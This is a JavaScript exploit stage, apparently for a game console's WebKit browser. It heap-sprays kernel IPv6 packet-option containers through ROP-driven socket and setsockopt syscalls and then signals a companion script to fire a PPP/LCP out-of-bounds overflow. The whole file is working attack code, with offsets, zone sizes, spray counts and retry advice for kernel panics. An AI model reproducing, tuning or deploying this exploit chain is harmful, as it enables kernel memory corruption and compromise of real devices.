// N1 spray payload: create N AF_INET6 sockets, each with a 254-zone ip6_pktopts
// container, hold them open, then beacon N1_READY so serve_ppp.sh (AUTO_INJECT=1)
// fires leak.py --inject. This is the WebKit half of a landing attempt:
//   - setsockopt(IPV6_PKTINFO) allocates the 0xd0 pktopts container -> 254-zone,
//     with a PKTINFO sub-buffer pointer at container+0x10
//   - setsockopt(IPV6_RTHDR, 152B) puts a 254-zone RTHDR sub-buffer ptr at +0x70
// so every victim is a full 254-zone container the overflow can land on.
//
// Attempt semantics: the sockets stay open as long as the User's Guide is open,
// so the overflow fires while the victims are live. Console SURVIVES = overflow
// landed on one of our containers (benign smear). Console PANICS = it hit a
// list-linked 254-zone neighbor instead -> raise SPRAY_N / tune CPU pinning and
// retry. Read-back (find the corrupted container + walk the re-aimed pointer) is
// phase 2 and needs a same-run in-ROP UDP signal + nanosleep (sockets die on a
// guide reload, so read-back cannot be a separate open).
//
// Uses the generalized per-call `forward` (console-proven in dce_f7stage4/5) so
// each socket's fd flows into its OWN setsockopts (the {socket}/{fd} shortcut is
// single-socket only). Budget: ~60 ROP words/victim, ~32 victims max per run.
// AF_INET6 (28) / SOCK_DGRAM (2) are core.js globals. Back up payload.js first.

const SPRAY_N = 28;
const IPPROTO_IPV6 = 41;
const IPV6_PKTINFO = 46; // 0x2e -> pktopts+0x10
const IPV6_RTHDR = 51;   // 0x33 -> pktopts+0x70
const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const RTHDR_LEN = 152;   // (ip6r_len+1)*8, ip6r_len=18 -> 254-zone sub-buffer
const PKTINFO_LEN = 20;  // in6_pktinfo: 16B addr + 4B ifindex

let st = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_run() {
  // One shared input buffer per option kind; the kernel copies it in per socket,
  // so identical contents across victims is fine.
  const rthdr = malloc(RTHDR_LEN);
  for (let i = 0; i < RTHDR_LEN; i++) write8(rthdr + i, 0);
  write8(rthdr + 1, 18); // ip6r_len
  write8(rthdr + 2, 0);  // ip6r_type = 0
  write8(rthdr + 3, 9);  // ip6r_segleft = len/2 (else EINVAL)

  const pktinfo = malloc(PKTINFO_LEN);
  for (let i = 0; i < PKTINFO_LEN; i++) write8(pktinfo + i, 0);

  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; }; // returns the RESULT slot (getpid is slot 0)
  const sk = [], pi = [], rt = [];
  for (let m = 0; m < SPRAY_N; m++) {
    const s = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
    const p = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_PKTINFO, pktinfo, PKTINFO_LEN]);
    const r = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, rthdr, RTHDR_LEN]);
    s.forward = [{ to: p, arg: 0 }, { to: r, arg: 0 }];
    sk.push(re(s)); pi.push(re(p)); rt.push(re(r));
  }
  st = { sk, pi, rt };
  return seq;
}

function poc_main() {
  if (!st) { beacon('N1SPRAY', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);

  let fds = 0, ok = 0;
  for (let m = 0; m < st.sk.length; m++) {
    const fd = slot(st.sk[m]);
    const okPi = slot(st.pi[m]) === 0;
    const okRt = slot(st.rt[m]) === 0;
    if (fd >= 0) fds++;
    if (fd >= 0 && okPi && okRt) ok++;
  }
  beacon('N1SPRAY', `sprayed=${st.sk.length} fds=${fds} full-ok=${ok} (254-zone pktopts: PKTINFO@+0x10, RTHDR@+0x70, held open)`);
  flush_beacons();

  if (ok === 0) {
    beacon('N1SPRAY', 'no healthy victims -> NOT arming auto-inject (check setsockopt errnos)');
    flush_beacons();
    return;
  }
  // Arm serve_ppp.sh AUTO_INJECT. buf1 = injector aim (OOB len = buf1*8+8);
  // mtail = LCP option tail count -> 254-zone (malloc = 4*mtail+6, 30<mtail<=62).
  beacon('N1_READY', `count=${ok} buf1=0x7f mtail=60`);
  flush_beacons();
}
